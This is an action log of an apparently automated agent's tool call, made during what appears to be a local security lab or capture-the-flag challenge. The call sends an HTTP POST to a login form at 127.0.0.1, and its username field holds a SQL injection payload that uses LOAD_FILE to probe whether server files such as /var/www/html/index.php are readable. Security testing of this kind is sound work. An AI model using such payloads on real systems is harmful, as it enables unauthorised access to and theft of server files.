# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, password=LOAD_FILE可用(LENGTH\u003e0); username=不可用或路径错误","directly_call_identifier":"test_load_file_availability","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"content-type":"application/x-www-form-urlencoded","keyword":"response","method":"POST","post-params":"username=admin' AND (LENGTH(LOAD_FILE('/var/www/html/index.php'))\u003e0)#\u0026password=x\u0026submit=submit","show-request":"yes","timeout":10,"url":"http://127.0.0.1:32812/index.php"}}
```

